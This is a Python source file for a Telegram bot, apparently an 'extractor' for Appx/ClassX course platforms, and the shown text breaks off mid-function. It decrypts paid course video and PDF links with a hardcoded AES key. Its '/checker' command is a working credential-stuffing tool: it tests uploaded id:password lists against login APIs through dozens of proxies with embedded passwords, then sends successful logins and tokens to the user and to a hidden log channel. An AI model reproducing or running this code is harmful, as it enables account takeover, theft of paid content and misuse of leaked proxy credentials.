import requests
import threading 
import json
import cloudscraper
from pyrogram import filters
from Extractor import app
import os
import asyncio
import aiohttp
import base64
from Crypto.Cipher import AES
from Extractor.modules.mix import v2_new
from Extractor.core.utils import forward_to_log
from pyrogram.types import User
from Crypto.Util.Padding import unpad
from base64 import b64decode
from bs4 import BeautifulSoup
from concurrent.futures import ThreadPoolExecutor
import time 
from config import PREMIUM_LOGS, join
from datetime import datetime
import pytz

import queue
import random
from urllib.parse import urlparse, quote


india_timezone = pytz.timezone('Asia/Kolkata')
current_time = datetime.now(india_timezone)
time_new = current_time.strftime("%d-%m-%Y %I:%M %p")


import base64

SECRET = "xtar"

def encrypt_link(url: str) -> str:
    data = f"{SECRET}|{url}"
    return base64.urlsafe_b64encode(data.encode()).decode()

def decrypt_link(enc: str) -> str:
    raw = base64.urlsafe_b64decode(enc).decode()
    key, url = raw.split("|", 1)
    if key != SECRET:
        raise ValueError("Invalid key")
    return url



def decrypt(enc):
    enc = b64decode(enc.split(':')[0])
    key = '638udh3829162018'.encode('utf-8')
    iv = 'fedcba9876543210'.encode('utf-8')
    if len(enc) == 0:
        return ""
    cipher = AES.new(key, AES.MODE_CBC, iv)
    plaintext = unpad(cipher.decrypt(enc), AES.block_size)
    return plaintext.decode('utf-8')

def decode_base64(encoded_str):
    try:
        decoded_bytes = base64.b64decode(encoded_str)
        decoded_str = decoded_bytes.decode('utf-8')
        return decoded_str
    except Exception as e:
        return f"Error decoding string: {e}"
async def fetch(session, url, headers):
    try:
        async with session.get(url, headers=headers) as response:
            if response.status != 200:
                print(f"Error fetching {url}: {response.status}")
                return {}
            content = await response.text()
            
            soup = BeautifulSoup(content, 'html.parser')
            return json.loads(str(soup))
    except Exception as e:
        print(f"An error occurred while fetching {url}: {str(e)}")
        return {}


async def extract_text_from_message(app, msg):
    # 1️⃣ reply text
    if msg.reply_to_message:
        if msg.reply_to_message.text:
            return msg.reply_to_message.text.strip()

        # 2️⃣ reply document (.txt)
        if msg.reply_to_message.document:
            file = await app.download_media(msg.reply_to_message.document)
            with open(file, "r", encoding="utf-8", errors="ignore") as f:
                return f.read().strip()

    # 3️⃣ direct command argument
    parts = msg.text.split(maxsplit=1)
    if len(parts) > 1:
        return parts[1].strip()

    return None



async def handle_course(session, api_base, bi, si, sn, topic, hdr1):
    ti = topic.get("topicid")
    tn = topic.get("topic_name")
    
    url = f"{api_base}/get/livecourseclassbycoursesubtopconceptapiv3?courseid={bi}&subjectid={si}&topicid={ti}&conceptid=&start=-1"
    r3 = await fetch(session, url, hdr1)
    video_data = sorted(r3.get("data", []), key=lambda x: x.get("id"))  

    
    tasks = [process_video(session, api_base, bi, si, sn, ti, tn, video, hdr1) for video in video_data]
    results = await asyncio.gather(*tasks)
    
    return [line for lines in results if lines for line in lines]

async def process_video(session, api_base, bi, si, sn, ti, tn, video, hdr1):
    vi = video.get("id")
    vn = video.get("Title")
    lines = []
    
    try:
        r4 = await fetch(session, f"{api_base}/get/fetchVideoDetailsById?course_id={bi}&video_id={vi}&ytflag=0&folder_wise_course=0", hdr1)
        
        if not r4 or not r4.get("data"):
            print(f"Skipping video ID {vi}: No data found.")
            return None

        vt = r4.get("data", {}).get("Title", "")
        vl = r4.get("data", {}).get("download_link", "")
        fl = r4.get("data", {}).get("video_id", "")
        
        if fl:
            dfl = decrypt(fl)
            final_link = f"https://youtu.be/{dfl}"
            lines.append(f"{vt}:{final_link}\n")

        if vl:
            dvl = decrypt(vl)
            if ".pdf" not in dvl: 
                lines.append(f"{vt}:{dvl}\n")
                 
        else:
            encrypted_links = r4.get("data", {}).get("encrypted_links", [])
            if encrypted_links:
                first_link = encrypted_links[0]
                a = first_link.get("path")
                k = first_link.get("key")
                if a and k:
                    da = decrypt(a)
                    k1 = decrypt(k)
                    k2 = decode_base64(k1)
                    lines.append(f"{vt}:{da}*{k2}\n")
                elif a:
                    da = decrypt(a)
                    lines.append(f"{vt}:{da}\n")
        
        if "material_type" in r4.get("data", {}):
            mt = r4["data"]["material_type"]
            if mt == "PDF":
                p1 = r4["data"].get("pdf_link", "")
                pk1 = r4["data"].get("pdf_encryption_key", "")
                p2 = r4["data"].get("pdf_link2", "")
                pk2 = r4["data"].get("pdf2_encryption_key", "")
                
                if p1 and pk1:
                    dp1 = decrypt(p1)
                    depk1 = decrypt(pk1)
                    if depk1 == "abcdefg":
                        lines.append(f"{vt}:{dp1}\n")
                    else:
                        lines.append(f"{vt}:{dp1}*{depk1}\n")
                if p2 and pk2:
                    dp2 = decrypt(p2)
                    depk2 = decrypt(pk2)
                    if depk2 == "abcdefg":
                        lines.append(f"{vt}:{dp2}\n")
                    else:
                        lines.append(f"{vt}:{dp2}*{depk2}\n")

        
        if "material_type" in r4.get("data", {}):
            mt = r4["data"]["material_type"]
            if mt == "VIDEO":
                p1 = r4["data"].get("pdf_link", "")
                pk1 = r4["data"].get("pdf_encryption_key", "")
                p2 = r4["data"].get("pdf_link2", "")
                pk2 = r4["data"].get("pdf2_encryption_key", "")
                
                if p1 and pk1:
                    dp1 = decrypt(p1)
                    depk1 = decrypt(pk1)
                    if depk1 == "abcdefg":
                        lines.append(f"{vt}:{dp1}\n")
                    else:
                        lines.append(f"{vt}:{dp1}*{depk1}\n")
                if p2 and pk2:
                    dp2 = decrypt(p2)
                    depk2 = decrypt(pk2)
                    if depk2 == "abcdefg":
                        lines.append(f"{vt}:{dp2}\n")
                    else:
                        lines.append(f"{vt}:{dp2}*{depk2}\n")
                        
        return lines
    
    except Exception as e:
        print(f"An error occurred while processing video ID {vi}: {str(e)}")
        return None

            
            
THREADPOOL = ThreadPoolExecutor(max_workers=1000)

@app.on_message(filters.command("xtar"))
async def enc_cmd(app, msg):
    data = await extract_text_from_message(app, msg)

    if not data:
        return await msg.reply_text(
            "❌ Reply to a link / txt file OR use:\n"
            "`/xtar <link>`",
            quote=True
        )

    enc = encrypt_link(data)
    await msg.reply_text(
        f"🔐 **Encrypted Data**:\n\n<code>{enc}</code>",
        quote=True
    )


@app.on_message(filters.command("subrato"))
async def dec_cmd(app, msg):
    data = await extract_text_from_message(app, msg)

    if not data:
        return await msg.reply_text(
            "❌ Reply to encrypted text / txt file OR use:\n"
            "`/subrato <encrypted>`",
            quote=True
        )

    try:
        url = decrypt_link(data)
        await msg.reply_text(
            f"🔓 **Decrypted Data**:\n\n<code>{url}</code>",
            quote=True
        )
    except Exception:
        await msg.reply_text("❌ Invalid encrypted data")



@app.on_message(filters.command(["appxlogin"]))

async def appex_v4_txt(app, message):
    THREADPOOL = ThreadPoolExecutor(max_workers=1000)
    api_prompt = (
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "🌐 <b>ᴇɴᴛᴇʀ ᴀᴘɪ ᴜʀʟ</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━\n\n"
        "📝 <b>ɪɴsᴛʀᴜᴄᴛɪᴏɴs:</b>\n"
        "• ᴅᴏɴ'ᴛ ɪɴᴄʟᴜᴅᴇ ʜᴛᴛᴘs://\n"
        "• ᴏɴʟʏ sᴇɴᴅ ᴅᴏᴍᴀɪɴ ɴᴀᴍᴇ\n\n"
        "📌 <b>ᴇxᴀᴍᴘʟᴇ:</b>\n"
        "<code>tcsexamzoneapi.classx.co.in</code>\n\n"
        "━━━━━━━━━━━━━━━━━━━━━"
    )
    api = await app.ask(message.chat.id, text=api_prompt)
    api_txt = api.text
    name = api_txt.split('.')[0].replace("api", "") if api else api_txt.split('.')[0]
    if "api" in api_txt:
        await appex_v5_txt(app, message, api_txt, name)
    else:
        error_msg = (
            "━━━━━━━━━━━━━━━━━━━━━\n"
            "❌ <b>ɪɴᴠᴀʟɪᴅ ᴀᴘɪ ᴜʀʟ</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━\n\n"
            "• ᴘʟᴇᴀsᴇ ᴄʜᴇᴄᴋ ʏᴏᴜʀ ᴜʀʟ\n"
            "• ᴜsᴇ /findapi ᴛᴏ ɢᴇᴛ ᴄᴏʀʀᴇᴄᴛ ᴀᴘɪ\n\n"
            "━━━━━━━━━━━━━━━━━━━━━"
        )
        await app.send_message(message.chat.id, error_msg)






# ════════════════════════ CHECKER PROXIES ════════════════════════
RAW_PROXY_LIST = [
    "http://tickets:proxyon145@191.102.165.164:12345",
    "http://tickets:proxyon145@107.175.37.77:12345",
    "http://hughmuir2:lisamarie11@us3.cactussstp.com:81",
    "http://uncpjndo:w77Ebc0h2A@ca1.cactussstp.com:81",
    "http://uncpjndo:w77Ebc0h2A@ca1.cactussstp.com:3129",
    "http://tickets:proxyon145@107.173.112.211:12345",
    "http://tickets:proxyon145@138.94.218.193:12345",
    "http://bvmbsmie:shibby2511@ca1.cactussstp.com:3129",
    "http://tickets:proxyon145@173.234.153.90:12345",
    "http://tickets:proxyon145@107.173.112.194:12345",
    "http://tickets:proxyon145@107.172.241.122:12345",
    "http://purevpn0s8732217:i67s60ep@px022507.pointtoserver.com:10780",
    "http://purevpn0s8732217:i67s60ep@px022409.pointtoserver.com:10780",
    "http://purevpn0s8732217:i67s60ep@px022408.pointtoserver.com:10780",
    "http://tickets:proxyon145@190.123.219.12:12345",
    "http://uncpjndo:w77Ebc0h2A@in1.cactussstp.com:3129",
    "http://bvmbsmie:shibby2511@in1.cactussstp.com:81",
    "http://bvmbsmie:shibby2511@my1.cactussstp.com:8080",
    "http://uncpjndo:w77Ebc0h2A@my1.cactussstp.com:81",
    "http://hughmuir2:lisamarie11@au1.cactussstp.com:3129",
    "http://bvmbsmie:shibby2511@au1.cactussstp.com:3129",
    "http://bvmbsmie:shibby2511@au1.cactussstp.com:8080",
    "http://bvmbsmie:shibby2511@my1.cactussstp.com:3129",
    "http://hughmuir2:lisamarie11@my1.cactussstp.com:8080",
    "http://tickets:proxyon145@107.150.71.30:12345",
    "http://tickets:proxyon145@5.157.5.100:12345",
    "http://tickets:proxyon145@107.150.71.197:12345",
    "http://purevpn0s8732217:i67s60ep@px013304.pointtoserver.com:10780",
    "http://purevpn0s8732217:i67s60ep@px031901.pointtoserver.com:10780",
    "http://purevpn0s13924134:%x9A{H{c{vE7@px031901.pointtoserver.com:10780",
    "http://purevpn0s8732217:i67s60ep@px016104.pointtoserver.com:10780",
    "http://purevpn0s13924134:%x9A{H{c{vE7@px022409.pointtoserver.com:10780",
    "http://purevpn0s13924134:%x9A{H{c{vE7@px022507.pointtoserver.com:10780",
    "http://purevpn0s13924134:%x9A{H{c{vE7@px016104.pointtoserver.com:10780",
    "http://purevpn0s8732217:i67s60ep@px040805.pointtoserver.com:10780",
    "http://purevpn0s8732217:i67s60ep@px410701.pointtoserver.com:10780",
    "http://purevpn0s13924134:%x9A{H{c{vE7@px380101.pointtoserver.com:10780",
    "http://purevpn0s8732217:i67s60ep@px380101.pointtoserver.com:10780",
    "http://purevpn0s13924134:%x9A{H{c{vE7@px040706.pointtoserver.com:10780",
    "http://purevpn0s8732217:i67s60ep@px022409.pointtoserver.com:10780",
    "http://purevpn0s8732217:i67s60ep@px591801.pointtoserver.com:10780",
    "http://purevpn0s8732217:i67s60ep@px051003.pointtoserver.com:10780",
    "http://purevpn0s8732217:i67s60ep@px040706.pointtoserver.com:10780",
    "http://purevpn0s8732217:i67s60ep@px180801.pointtoserver.com:10780",
    "http://purevpn0s13924134:%x9A{H{c{vE7@px040805.pointtoserver.com:10780",
    "http://purevpn0s8732217:i67s60ep@px400408.pointtoserver.com:10780",
    "http://purevpn0s13924134:%x9A{H{c{vE7@px420602.pointtoserver.com:10780",
    "http://purevpn0s13924134:%x9A{H{c{vE7@px520401.pointtoserver.com:10780",
    "http://purevpn0s8732217:i67s60ep@px420602.pointtoserver.com:10780",
    "http://purevpn0s8732217:i67s60ep@px241104.pointtoserver.com:10780",
    "http://purevpn0s8732217:i67s60ep@px121102.pointtoserver.com:10780",
    "http://purevpn0s13811607:Wb%lj!uEc5&a@px270401.pointtoserver.com:10780",
    "http://purevpn0s13924134:%x9A{H{c{vE7@px440401.pointtoserver.com:10780",
    "http://purevpn0s8732217:i67s60ep@px440401.pointtoserver.com:10780",
    "http://purevpn0s13924134:%x9A{H{c{vE7@px121102.pointtoserver.com:10780",
    "http://purevpn0s13924134:%x9A{H{c{vE7@px121101.pointtoserver.com:10780",
    "http://purevpn0s13924134:%x9A{H{c{vE7@px121001.pointtoserver.com:10780",
    "http://purevpn0s8732217:i67s60ep@px152201.pointtoserver.com:10780",
    "http://purevpn0s14009653:yLMFg4SL52Uua7@px022409.pointtoserver.com:10780",
    "http://purevpn0s14009653:yLMFg4SL52Uua7@px591801.pointtoserver.com:10780",
    "http://purevpn0s14009653:yLMFg4SL52Uua7@px040805.pointtoserver.com:10780",
    "http://purevpn0s14009653:yLMFg4SL52Uua7@px410701.pointtoserver.com:10780",
    "http://purevpn0s14009653:yLMFg4SL52Uua7@px180801.pointtoserver.com:10780",
    "http://purevpn0s14009653:yLMFg4SL52Uua7@px420602.pointtoserver.com:10780",
    "http://purevpn0s14009653:yLMFg4SL52Uua7@px241102.pointtoserver.com:10780",
]


def normalize_proxy(proxy_url):
    """Special chars (% { } ! &) wale proxies properly encode karta hai warna requests fail hota hai"""
    try:
        p = urlparse(proxy_url)
        if p.username and p.password:
            port_part = f":{p.port}" if p.port else ""
            netloc = f"{quote(p.username, safe='')}:{quote(p.password, safe='')}@{p.hostname}{port_part}"
            return f"{p.scheme}://{netloc}"
    except Exception:
        pass
    return proxy_url


PROXY_LIST = [normalize_proxy(p) for p in RAW_PROXY_LIST]

CHECKER_TIMEOUT = 25      # har request ka timeout (sec)
PROXY_WAIT_MIN = 10       # ek proxy pe 2 checks ke beech min wait (sec)
PROXY_WAIT_MAX = 15       # max wait (sec)
MAX_PROXY_ERRORS = 3      # itne consecutive errors = proxy dead
PROXY_TEST_TIMEOUT = 12


def parse_credential_line(line, default_api):
    """
    2 formats support:
      1. id:pass       → default API pe check hoga
      2. url:id:pass   → url IGNORE hoga, id:pass default API pe check hoga
    Return: (api_base, email, password) ya None
    """
    line = line.strip()
    if not line:
        return None

    # url:id:pass (scheme ke saath) → url skip, id:pass lo
    if line.startswith(("http://", "https://")):
        rest = line.split("://", 1)[1]
        parts = rest.split(":", 2)
        if len(parts) == 3:
            email, password = parts[1], parts[2]
            if email.strip() and password.strip():
                return default_api, email.strip(), password.strip()
        return None

    # url:id:pass (bina scheme) → url skip, id:pass lo
    parts = line.split(":", 2)
    if len(parts) == 3:
        first = parts[0].strip()
        # pehla part domain lag raha hai (dot + letters, @ nahi)
        if "." in first and "@" not in first and " " not in first and any(c.isalpha() for c in first):
            email, password = parts[1], parts[2]
            if email.strip() and password.strip():
                return default_api, email.strip(), password.strip()

    # normal id:pass
    parts = line.split(":", 1)
    if len(parts) == 2:
        email, password = parts[0].strip(), parts[1].strip()
        if email and password:
            return default_api, email, password

    return None




def test_proxy_alive(proxy, api_base):
    """Proxy ko target API pe test — koi bhi response aaya to proxy alive hai"""
    try:
        requests.get(
            api_base,
            proxies={"http": proxy, "https": proxy},
            timeout=PROXY_TEST_TIMEOUT,
            allow_redirects=False,
        )
        return True
    except Exception:
        return False


def validate_proxies_blocking(api_base):
    """Saare proxies parallel me test — sirf active wale return"""
    alive = []
    with ThreadPoolExecutor(max_workers=max(1, min(len(PROXY_LIST), 100))) as ex:
        futures = {ex.submit(test_proxy_alive, p, api_base): p for p in PROXY_LIST}
        for fut, proxy in futures.items():
            try:
                if fut.result(timeout=40):
                    alive.append(proxy)
            except Exception:
                pass
    return alive


def check_login(api_url, email, password, proxies_dict, scraper):
    """
    Ek credential check karta hai.
    Success → formatted entry (str)
    Galat id/pass → None
    Proxy/connection error → exception raise (worker handle karega)
    """
    login_url = f"{api_url}/post/userLogin"
    headers = {
        "Auth-Key": "appxapi",
        "User-Id": "-2",
        "Authorization": "",
        "User_app_category": "",
        "Language": "en",
        "Content-Type": "application/x-www-form-urlencoded",
        "Accept-Encoding": "gzip, deflate",
        "User-Agent": "okhttp/4.9.1",
    }
    data = {"email": email, "password": password}

    response_json = requests.post(
        login_url, data=data, headers=headers,
        proxies=proxies_dict, timeout=CHECKER_TIMEOUT
    ).json()
    status = response_json.get("status")

    # 203 → alternative login method
    if status == 203:
        second_url = f"{api_url}/post/userLogin?extra_details=0"
        second_headers = {
            "auth-key": "appxapi",
            "client-service": "Appx",
            "source": "website",
            "user-agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
            "accept": "*/*",
            "accept-language": "en-GB,en-US;q=0.9,en;q=0.8",
            "Content-Type": "application/x-www-form-urlencoded",
        }
        second_data = {
            "source": "website",
            "phone": email,
            "email": email,
            "password": password,
            "extra_details": "1",
        }
        response_json = requests.post(
            second_url, headers=second_headers, data=second_data,
            proxies=proxies_dict, timeout=CHECKER_TIMEOUT
        ).json()
        status = response_json.get("status")

    if status != 200 or not isinstance(response_json.get("data"), dict):
        return None

    userid = response_json["data"].get("userid")
    token = response_json["data"].get("token")
    if not userid or not token:
        return None

    # batches fetch
    hdr1 = {
        "Client-Service": "Appx",
        "source": "website",
        "Auth-Key": "appxapi",
        "Authorization": token,
        "User-ID": str(userid),
    }
    mc1 = scraper.get(
        f"{api_url}/get/mycoursev2?userid={userid}",
        headers=hdr1, proxies=proxies_dict, timeout=CHECKER_TIMEOUT
    ).json()

    batches = []
    course_data = mc1.get("data")
    if isinstance(course_data, list):
        for ct in course_data:
            ci = ct.get("id")
            cn = ct.get("course_name")
            price = ct.get("price")
            try:
                is_free = float(str(price).strip()) == 0
            except (ValueError, TypeError):
                is_free = False
            tag = "free" if is_free else "paid"
            batches.append(f"• {ci} ☆ {cn} ({tag})")

    api_domain = api_url.replace("https://", "").replace("http://", "").strip("/")

    if batches:
        batch_text = f"📦 Batches ({len(batches)}):\n" + "\n".join(batches)
    else:
        batch_text = "📦 Batches: None"

    return (
        "✅ Login Success\n"
        f"{email}*{password}\n\n"
        "🔑 Appx Token:\n"
        f"`{token}`\n\n"
        f"🌐 API: {api_domain}\n\n"
        f"{batch_text}"
    )


def proxy_worker(proxy, main_api_base, cred_queue, state, lock):
    """Ek proxy ka worker — ek time pe EK check, phir 10-15 sec wait, phir next"""
    proxies_dict = {"http": proxy, "https": proxy}
    try:
        scraper = cloudscraper.create_scraper()
    except Exception:
        scraper = requests.Session()

    consecutive_errors = 0

    while True:
        try:
            idx, api_url, email, password = cred_queue.get_nowait()
        except queue.Empty:
            return

        try:
            entry = check_login(api_url, email, password, proxies_dict, scraper)
            consecutive_errors = 0
            with lock:
                state["checked"] += 1
                if entry:
                    state["success"] += 1
                    state["results"].append((idx, entry))
        except (requests.exceptions.RequestException, ValueError, OSError):
            # proxy/connection level problem
            consecutive_errors += 1
            if consecutive_errors >= MAX_PROXY_ERRORS:
                # proxy sach me dead hai? independent test karke dekho
                if test_proxy_alive(proxy, main_api_base):
                    # proxy zinda hai → credential/API ka issue → failed count karo
                    consecutive_errors = 0
                    with lock:
                        state["checked"] += 1
                else:
                    # proxy dead — mark karo, credential wapas queue me daal do
                    with lock:
                        state["dead_proxies"].add(proxy)
                    cred_queue.put((idx, api_url, email, password))
                    return
            else:
                # transient error → credential wapas queue me, doosri proxy uthayegi
                cred_queue.put((idx, api_url, email, password))
        except Exception:
            # kuch aur gadbad → failed count
            consecutive_errors = 0
            with lock:
                state["checked"] += 1

        time.sleep(random.randint(PROXY_WAIT_MIN, PROXY_WAIT_MAX))


def run_checker_blocking(main_api_base, active_proxies, cred_queue, state, lock):
    """Har active proxy pe ek worker thread — sab parallel chalte hain"""
    current_proxies = list(active_proxies)
    rounds = 0

    while True:
        pending = cred_queue.qsize()
        if rounds == 0:
            use_proxies = current_proxies
        else:
            use_proxies = current_proxies[:min(len(current_proxies), max(4, pending * 2))]

        threads = []
        for proxy in use_proxies:
            t = threading.Thread(
                target=proxy_worker,
                args=(proxy, main_api_base, cred_queue, state, lock),
                daemon=True,
            )
            t.start()
            threads.append(t)
        for t in threads:
            t.join()

        # dead proxies hata do — aage use nahi honge
        current_proxies = [p for p in current_proxies if p not in state["dead_proxies"]]

        # jo credentials requeue hue par kisi ne uthaye nahi
        leftovers = []
        while True:
            try:
                leftovers.append(cred_queue.get_nowait())
            except queue.Empty:
                break

        if not leftovers:
            state["unchecked"] = 0
            return

        if not current_proxies:
            state["unchecked"] = len(leftovers)
            return

        for item in leftovers:
            cred_queue.put(item)

        rounds += 1
        if rounds >= 15:
            state["unchecked"] = len(leftovers)
            return


@app.on_message(filters.command(["checker"]))
async def checker_command(app, message):
    api_prompt = (
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "🌐 <b>ᴇɴᴛᴇʀ ᴀᴘɪ ᴜʀʟ</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━\n\n"
        "📝 <b>ɪɴsᴛʀᴜᴄᴛɪᴏɴs:</b>\n"
        "• ᴅᴏɴ'ᴛ ɪɴᴄʟᴜᴅᴇ ʜᴛᴛᴘs://\n"
        "• ᴏɴʟʏ sᴇɴᴅ ᴅᴏᴍᴀɪɴ ɴᴀᴍᴇ\n\n"
        "📌 <b>ᴇxᴀᴍᴘʟᴇ:</b>\n"
        "<code>tcsexamzoneapi.classx.co.in</code>\n\n"
        "━━━━━━━━━━━━━━━━━━━━━"
    )
    api_msg = await app.ask(message.chat.id, text=api_prompt)
    api_txt = (api_msg.text or "").strip()

    if not api_txt:
        return await message.reply_text("❌ Invalid API URL!")

    api_base = api_txt.replace("http://", "https://") if api_txt.startswith(("http://", "https://")) else f"https://{api_txt}"
    app_name = api_base.replace("http://", "").replace("https://", "").replace("api.classx.co.in", "").replace("api.akamai.net.in", "").replace("apinew.teachx.in", "").replace("api.cloudflare.net.in", "").replace("api.appx.co.in", "").replace("/", "").strip()

    file_prompt = (
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "📄 <b>sᴇɴᴅ ᴄʀᴇᴅᴇɴᴛɪᴀʟs ғɪʟᴇ</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━\n\n"
        "📝 <b>ғɪʟᴇ ғᴏʀᴍᴀᴛ (2 ᴛʏᴘᴇs ᴏᴋ):</b>\n"
        "• <code>id:password</code>\n"
        "• <code>url:id:password</code>\n\n"
        "📌 <b>ᴇxᴀᴍᴘʟᴇ:</b>\n"
        "<code>9769696969:password123</code>\n"
        "<code>parmaracademyapi.classx.co.in:9769696969:password123</code>\n\n"
        "━━━━━━━━━━━━━━━━━━━━━"
    )
    file_msg = await app.ask(message.chat.id, text=file_prompt)

    if not file_msg or not file_msg.document:
        return await message.reply_text("❌ Please send a .txt file!")

    file_path = await app.download_media(file_msg.document)
    with open(file_path, "r", encoding="utf-8", errors="ignore") as f:
        lines = f.read().strip().split("\n")
    os.remove(file_path)

    parsed_creds = []
    for line in lines:
        parsed = parse_credential_line(line, api_base)
        if parsed:
            parsed_creds.append(parsed)

    if not parsed_creds:
        return await message.reply_text("❌ File is empty or invalid format!")

    total = len(parsed_creds)

    # ── Proxies validate karo ──
    validating_msg = await message.reply_text(
        f"🔌 Validating <b>{len(PROXY_LIST)}</b> proxies...\n⏳ Please wait..."
    )

    loop = asyncio.get_event_loop()
    active_proxies = await loop.run_in_executor(None, validate_proxies_blocking, api_base)

    if not active_proxies:
        return await validating_msg.edit_text(
            "❌ <b>No active proxies found!</b>\nTry again later."
        )

    processing_msg = await validating_msg.edit_text(
        f"✅ <b>{len(active_proxies)}/{len(PROXY_LIST)}</b> proxies active!\n\n"
        f"🔄 Checking <b>{total}</b> credentials...\n"
        f"⚡ ~{len(active_proxies)} parallel checks har 10-15 sec me"
    )

    # ── Queue + state setup ──
    cred_queue = queue.Queue()
    for i, (api_url, email, password) in enumerate(parsed_creds):
        cred_queue.put((i, api_url, email, password))

    state = {
        "checked": 0,
        "success": 0,
        "results": [],
        "dead_proxies": set(),
        "unchecked": 0,
    }
    lock = threading.Lock()
    start_time = time.time()

    async def _run_checker():
        return await loop.run_in_executor(
            None, run_checker_blocking, api_base, active_proxies, cred_queue, state, lock
        )

    checker_task = asyncio.create_task(_run_checker())

    async def _progress_updater():
        # progress sirf HAR 60 SEC me update hota hai
        while not checker_task.done():
            await asyncio.sleep(60)
            if checker_task.done():
                break
            checked = state["checked"]
            success = state["success"]
            elapsed = int(time.time() - start_time)
            mins, secs = divmod(elapsed, 60)
            active_now = len(active_proxies) - len(state["dead_proxies"])
            try:
                await processing_msg.edit_text(
                    "🔄 <b>Checking Credentials...</b>\n\n"
                    f"📊 Total: {total}\n"
                    f"✅ Checked: {checked}\n"
                    f"🎯 Success: {success}\n\n"
                    f"🌐 Active Proxies: {active_now}\n"
                    f"⏱️ Elapsed: {mins}m {secs}s"
                )
            except Exception:
                pass

    updater_task = asyncio.create_task(_progress_updater())

    try:
        await checker_task
    except Exception as e:
        print(f"Checker error: {str(e)}")
    finally:
        updater_task.cancel()

    # ── Results (file me SIRF successful logins) ──
    success_count = state["success"]
    checked_count = state["checked"]
    unchecked = state["unchecked"]
    failed_count = checked_count - success_count

    results_sorted = [entry for _, entry in sorted(state["results"], key=lambda x: x[0])]

    if success_count > 0:
        output_file = f"checker_results_{app_name}_{datetime.now(india_timezone).strftime('%d%m%Y_%H%M%S')}.txt"

        with open(output_file, "w", encoding="utf-8") as f:
            f.write(("\n\n" + "━" * 25 + "\n\n").join(results_sorted))

        caption = (
            f"✅ <b>Checker Complete!</b>\n\n"
            f"🌐 <b>API:</b> {api_base}\n"
            f"🔌 <b>Proxies:</b> {len(active_proxies)}/{len(PROXY_LIST)} active\n"
            f"📊 <b>Total:</b> {total}\n"
            f"✅ <b>Success:</b> {success_count}\n"
            f"❌ <b>Failed:</b> {failed_count}\n"
            + (f"⚠️ <b>Unchecked:</b> {unchecked}\n" if unchecked else "")
            + f"\n📁 <b>File me sirf successful logins hain</b>\n"
            f"📅 <b>Date:</b> {time_new}\n"
            "━━━━━━━━━━━━━━━━━━━━━\n"
            "🔰 Maintained by @imxTaR"
        )

        try:
            await app.send_document(message.chat.id, document=output_file, caption=caption)
            await app.send_document(PREMIUM_LOGS, document=output_file, caption=caption)
        except Exception as e:
            print(f"Error sending document: {str(e)}")
        finally:
            if os.path.exists(output_file):
                os.remove(output_file)
    else:
        no_result = (
            f"❌ <b>No successful logins found!</b>\n\n"
            f"🌐 <b>API:</b> {api_base}\n"
            f"📊 <b>Total:</b> {total}\n"
            f"✅ <b>Success:</b> 0\n"
            f"❌ <b>Failed:</b> {failed_count}\n"
            + (f"⚠️ <b>Unchecked:</b> {unchecked}" if unchecked else "")
        )
        await message.reply_text(no_result)

    try:
        await processing_msg.delete()
    except Exception:
        pass

    
            
          




        
async def appex_v5_txt(app, message, api, name):
   
    api_base = api.replace("http://", "https://") if api.startswith(("http://", "https://")) else f"https://{api}"
    app_name = api_base.replace("http://", " ").replace("https://", " ").replace("api.classx.co.in"," ").replace("api.akamai.net.in", " ").replace("apinew.teachx.in", " ").replace("api.cloudflare.net.in", " ").replace("api.appx.co.in", " ").replace("/", " ")
    
    login_prompt = (
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "🎭 <b>ᴜɢ ᴇxᴛʀᴀᴄᴛᴏʀ ᴘʀᴏ</b> 🎭\n"
        "━━━━━━━━━━━━━━━━━━━━━\n\n"
        "📝 <b>ʜᴏᴡ ᴛᴏ ʟᴏɢɪɴ:</b>\n\n"
        "1️⃣ ᴜsᴇ ɪᴅ & ᴘᴀssᴡᴏʀᴅ:\n"
        "   <code>ID*Password</code>\n\n"
        "2️⃣ ᴏʀ ᴜsᴇ ᴛᴏᴋᴇɴ ᴅɪʀᴇᴄᴛʟʏ\n\n"
        "📌 <b>ᴇxᴀᴍᴘʟᴇs:</b>\n"
        "• ɪᴅ/ᴘᴀss ➠ <code>9769696969*password123</code>\n"
        "• ᴛᴏᴋᴇɴ ➠ <code>eyJhbGciOiJIUzI1...</code>\n\n"
        "━━━━━━━━━━━━━━━━━━━━━"
    )
    
    input1 = await app.ask(message.chat.id, login_prompt)
    await forward_to_log(input1, "Appex Extractor")
    raw_text = input1.text.strip()
    
    if '*' in raw_text:
        email, password = raw_text.split("*")
        raw_url = f"{api_base}/post/userLogin"
        headers = {
            "Auth-Key": "appxapi",
            "User-Id": "-2",
            "Authorization": "",
            "User_app_category": "",
            "Language": "en",
            "Content-Type": "application/x-www-form-urlencoded",
            "Accept-Encoding": "gzip, deflate",
            "User-Agent": "okhttp/4.9.1"
        }
        data = {"email": email, "password": password}
        
        try:
            response = requests.post(raw_url, data=data, headers=headers).json()
            status = response.get("status")

            if status == 200:
                userid = response["data"]["userid"]
                token = response["data"]["token"]
            
            elif status == 203:
                second_api_url = f"{api_base}/post/userLogin?extra_details=0"
                second_headers = {
                    "auth-key": "appxapi",
                    "client-service": "Appx",
                    "source": "website",
                    "user-agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
                    "accept": "*/*",
                    "accept-language": "en-GB,en-US;q=0.9,en;q=0.8"
                }
                second_data = {
                    "source": "website",
                    "phone": email,
                    "email": email,
                    "password": password,
                    "extra_details": "1"
                }
                
                second_response = requests.post(second_api_url, headers=second_headers, data=second_data).json()
                if second_response.get("status") == 200:
                    userid = second_response["data"]["userid"]
                    token = second_response["data"]["token"]
        except Exception as e:
            error_msg = (
                "❌ <b>Login Failed</b>\n\n"
                f"Error: {str(e)}\n\n"
                "Please check your credentials and try again."
            )
            return await message.reply_text(error_msg)
                               
        hdr1 = {
            "Client-Service": "Appx",
            "source": "website",
            "Auth-Key": "appxapi",
            "Authorization": token,
            "User-ID": "1234"
        }
        
    else:
        userid = "extracted_userid_from_token"
        token = raw_text
        hdr1 = {
            "Client-Service": "Appx",
